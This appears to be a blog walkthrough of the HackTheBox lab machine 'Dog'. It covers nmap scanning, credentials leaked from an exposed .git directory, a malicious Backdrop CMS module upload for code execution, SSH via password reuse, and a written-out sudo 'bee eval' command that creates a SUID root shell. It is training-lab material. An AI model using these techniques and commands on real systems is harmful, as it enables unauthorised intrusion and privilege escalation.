---
title: "Hackthebox Dog Walkthrough"
description: "Hackthebox Dog Walkthrough"
date: 2026-11-06 10:05:14 +0530
categories: [Walkthrough]
tags: [hackthebox,Dog,Walkthrough,Linux]
image :
    path : /assets/img/dog/banner.png
---

- Dog is a Linux Easy Level Machine . an exposed `.git` directory leaks the Backdrop CMS database password , i log into the admin panel as tiffany and drop an authenticated module RCE , reuse that same password to SSH as johncusack , and escalate through a `sudo bee` rule that runs arbitrary PHP as root .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- nmap shows SSH and an Apache site running Backdrop CMS , and nmap's http-git script already flags an exposed repository .

```
$ nmap -sC -sV -p- 10.129.3.127 --min-rate=5000 -oN dog.nmap

22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu
80/tcp open  http    Apache httpd 2.4.41
| http-git:
|_    Last commit message: todo: customize url aliases ...
|_http-generator: Backdrop CMS 1
```

![](/assets/img/dog/20260105172102.png)

- dumping the `.git` directory gives me the site config , and `settings.php` exposes the database connection string along with an email domain `@dog.htb` .

```
mysql://root:BackDropJ2024DS2024@127.0.0.1/backdrop
```

- the git history also leaks a valid username .

![](/assets/img/dog/20260105172243.png)

```
tiffany@dog.htb
```

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- that database password works for the Backdrop admin login as tiffany .

```
tiffany:BackDropJ2024DS2024
```

- Backdrop lets an admin install modules from an uploaded archive , so i package a malicious module ( the classic backdrop-rce ) and install it to get code execution as www-data .

```
www-data@dog:/home$ ls
jobert  johncusack
```

- none of the user hashes in the database crack , but the database password gets reused . it's the ssh password for johncusack .

```
$ ssh johncusack@10.129.3.127
johncusack@dog:~$ cat user.txt
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- `sudo -l` shows johncusack can run the Backdrop `bee` CLI as root .

```
johncusack@dog:~$ sudo -l
    (ALL : ALL) /usr/local/bin/bee
```

- `bee eval` runs arbitrary PHP , but it needs a bootstrapped Backdrop root . pointing it at the web root with `--root` fixes that , and from there i just shell out as root to make a SUID copy of bash .

```
sudo /usr/local/bin/bee --root=/var/www/html eval "echo shell_exec('cp /bin/bash /tmp/bash && chmod u+s /tmp/bash');"
johncusack@dog:/tmp$ /tmp/bash -p
bash-5.0# cat /root/root.txt
```

- Dog done . an exposed `.git` leaking the CMS db password , an authenticated Backdrop module upload for the foothold , password reuse into SSH , and a `sudo bee eval` rule abused to run PHP as root .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
